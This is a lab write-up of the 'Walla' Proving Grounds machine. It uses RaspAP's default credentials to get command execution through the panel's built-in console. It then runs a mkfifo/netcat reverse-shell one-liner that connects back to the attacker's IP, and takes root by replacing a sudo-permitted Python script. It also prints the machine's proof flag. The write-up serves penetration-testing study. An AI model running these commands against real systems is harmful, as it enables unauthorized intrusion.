---
title: "Walla - Writeup"
linkTitle: "Walla"
weight: 6
featured: true
platform: "PG"
name: "Walla"
os: "Linux"
difficulty: "Easy"
release: "N/A"
ip: "192.168.242.97"
# Drop a real avatar at static/img/pg/walla.png and uncomment:
# avatar: "/img/pg/walla.png"
tags: ["linux", "raspap", "default-credentials", "web-console", "reverse-shell", "sudo-privesc", "python-script-replacement"]
description: "Easy Linux box running RaspAP behind HTTP basic auth. Default credentials unlock the panel's built-in System Console, giving direct command execution as www-data, and a sudo rule on a replaceable Python script hands over root."
---

{{< htb name="Walla" os="Linux" difficulty="Easy" ip="192.168.242.97" platform="PG" >}}

## Reconnaissance

```
(root㉿kali)# nmap 192.168.242.97 -p22,23,25,53,422,8091,42042 -sCV
```
```
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2
23/tcp    open  telnet     Linux telnetd
25/tcp    open  smtp       Postfix smtpd
8091/tcp  open  http       lighttpd 1.4.53
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
| http-auth:
|_  Basic realm=RaspAP
42042/tcp open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2
```

Port 8091 is protected by HTTP basic auth for a realm named **RaspAP**, a Linux wireless router management panel, worth checking for default credentials before anything else.

## Enumeration

```
(root㉿kali)# google: raspap default password
```

![Google search result confirming RaspAP's default credentials, admin and secret](/img/pg/walla/01-raspap-default-creds-search.png)

RaspAP's documented defaults, `admin:secret`, log straight into the panel. Inside, **System → Console** exposes a browser-based terminal built into the app itself.

![RaspAP's System > Console tab showing an embedded web shell as user on the target host](/img/pg/walla/02-raspap-system-console.png)

No further exploit is needed, the panel ships its own command execution surface by design.

## Initial Foothold

Using the embedded console to spawn a proper reverse shell back to the attacking machine, rather than working through the restricted browser terminal.

```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.45.192 4411>/tmp/f
```

```
(root㉿kali)# nc -lnvp 4411
```
```
listening on [any] 4411 ...
connect to [192.168.45.192] from (UNKNOWN) [192.168.127.97] 36022
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The console runs as the web server's own user, `www-data`, not a dedicated RaspAP account, confirming the shell comes straight from the panel's PHP process.

```
$ python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@walla:/var/www/html/includes$ sudo -l
```
```
User www-data may run the following commands on walla:
    (ALL) NOPASSWD: /sbin/ifup
    (ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
    (ALL) NOPASSWD: /bin/systemctl start hostapd.service
    (ALL) NOPASSWD: /bin/systemctl stop hostapd.service
    (ALL) NOPASSWD: /bin/systemctl start dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl stop dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl restart dnsmasq.service
```

```
www-data@walla:/home/walter$ ls -la
```
```
-rw------- 1 www-data walter     33 Jul 14 09:37 local.txt
-rw-r--r-- 1 root     root      251 Sep 17  2020 wifi_reset.py
```

`wifi_reset.py` is owned by root and readable by `www-data`'s own group permissions on `local.txt`.

## Privilege Escalation

`www-data` can run `/usr/bin/python /home/walter/wifi_reset.py` as root with no password. The script itself is root-owned and can't be edited directly, but nothing stops it from being deleted and replaced entirely, since the containing directory is writable.

```
www-data@walla:/home/walter$ echo "import os;os.system('/bin/bash')" > file
www-data@walla:/home/walter$ rm wifi_reset.py
www-data@walla:/home/walter$ mv file wifi_reset.py
```

```
www-data@walla:/home/walter$ sudo /usr/bin/python /home/walter/wifi_reset.py
```
```
root@walla:~# cat /root/proof.txt
7e6a9c4d3f95f845fae75009051f64fc
```

Running the replaced script as root through the existing NOPASSWD sudo rule drops straight into a root shell.

## Lessons learned

- A management panel sitting behind HTTP basic auth is worth checking for documented default credentials before anything else, RaspAP's `admin:secret` is in its own official docs and unlocks the panel directly.
- A panel that ships its own "Console" or "Terminal" feature is effectively built-in RCE once authenticated, there's no need to chain a separate web exploit when the application hands over command execution itself.
- A NOPASSWD sudo rule naming a specific script, rather than an interpreter directly, is only as strong as the permissions on that script's directory. If the directory is writable, the script can simply be deleted and replaced, the sudo rule then runs whatever is put in its place.
- Checking file ownership on a sudo-permitted script (`ls -la`) before attempting anything more complex quickly reveals whether a direct replacement is even possible.
